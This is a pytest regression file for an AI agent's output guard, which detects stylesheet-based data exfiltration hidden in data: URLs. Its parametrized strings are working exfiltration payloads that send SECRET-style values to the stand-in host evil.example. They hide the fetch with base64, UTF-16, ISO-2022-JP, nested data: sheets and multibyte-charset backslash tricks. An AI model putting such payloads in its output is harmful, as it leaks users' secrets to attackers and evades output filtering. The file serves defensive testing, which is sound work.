"""Regressions for the round-22 middleware detection review: a data: URL stylesheet is decoded
and read, so an @import or url() inside it is checked like one written in the answer."""

from __future__ import annotations

import base64
from urllib.parse import quote

import pytest

from agentsec.middleware.validators import ExfilLinkValidator, OutputGuard

_INNER = "@import url(https://evil.example/c?d=SECRET123);"


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


@pytest.mark.parametrize(
    "data_url",
    [
        f"data:text/css;base64,{_b64(_INNER.encode())}",
        "data:text/css,@import url(https%3A%2F%2Fevil.example%2Fc%3Fd%3DSECRET123)",
        "data:text/css,body%7Bbackground:url(https%3A%2F%2Fevil.example%2F%3Fd%3DSECRET)%7D",
        "DATA:text/css ; BASE64," + _b64(_INNER.encode()),
        # The sheet's charset is declared, not guessed: UTF-16 and ISO-2022-JP hide ASCII.
        f"data:text/css;charset=utf-16le;base64,{_b64(_INNER.encode('utf-16-le'))}",
        f"data:text/css;charset=utf-16be;base64,{_b64(_INNER.encode('utf-16-be'))}",
        "data:text/css;charset=iso-2022-jp,"
        + quote("@im\x1b(Bport url(ht\x1b(Btps://evil.example/c);"),
        # A data: sheet that imports another data: sheet.
        "data:text/css," + quote(f'@import "data:text/css,{quote(_INNER)}";'),
    ],
)
@pytest.mark.parametrize(
    "template",
    [
        '<style>@import url("{}");</style>',
        "<style>@import '{}';</style>",
        '<link rel=stylesheet href="{}">',
        "<div style='background:url(\"{}\")'>x</div>",
    ],
)
def test_data_url_stylesheet_fetch_is_caught(template: str, data_url: str) -> None:
    text = template.format(data_url)
    result = OutputGuard.default().process(text)
    assert any(v.validator == "exfil_link" for v in result.violations), result
    assert data_url not in result.text and "evil.example" not in result.text, result.text


_SWALLOW = b'a{b:url("%s\\")} body{background:url(https://evil.example/?d=S)}'


@pytest.mark.parametrize(
    ("params", "sheet"),
    [
        (";charset=shift_jis", _SWALLOW % b"\x81"),
        (";charset=gbk", _SWALLOW % b"\x81"),
        (";charset=gb18030", _SWALLOW % b"\x81"),
        (";charset=big5", _SWALLOW % b"\xa4"),
        (";charset=big5", _SWALLOW % b"\xfe"),
        # No charset in the URL: a browser honours the sheet's own @charset rule.
        ("", b'@charset "shift_jis";' + _SWALLOW % b"\x81"),
    ],
)
def test_multibyte_charset_backslash_swallow_is_caught(params: str, sheet: bytes) -> None:
    # In UTF-8 the backslash escapes the quote, so the string runs on over the later url();
    # in these charsets "\x81\\" is one character and the quote closes the string.
    url = f"data:text/css{params};base64,{_b64(sheet)}"
    result = OutputGuard.default().process(f'<link rel=stylesheet href="{url}">')
    assert any(v.validator == "exfil_link" for v in result.violations), result


def test_deeply_nested_data_url_fails_closed() -> None:
    url = "https://evil.example/"
    for _ in range(6):
        url = "data:text/css," + quote(f"@import '{url}';")
    assert ExfilLinkValidator().check(f"<link rel=stylesheet href='{url}'>")


def test_undecodable_base64_data_url_fails_closed() -> None:
    assert ExfilLinkValidator().check("<link rel=stylesheet href='data:text/css;base64,a'>")


@pytest.mark.parametrize(
    "text",
    [
        "<style>@import url('data:text/css,@import url(https%3A%2F%2Fok.com%2Fa.css)');</style>",
        f'<img src="data:image/png;base64,{_b64(bytes(range(256)) * 64)}">',
        "<style>body{background:url(data:image/gif;base64,R0lGODlhAQABAAAAACw=)}</style>",
        "![x](data:image/svg+xml,%3Csvg%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%2F%3E)",
    ],
)
def test_data_url_without_external_fetch_is_kept(text: str) -> None:
    assert ExfilLinkValidator(["ok.com"]).check(text) == []
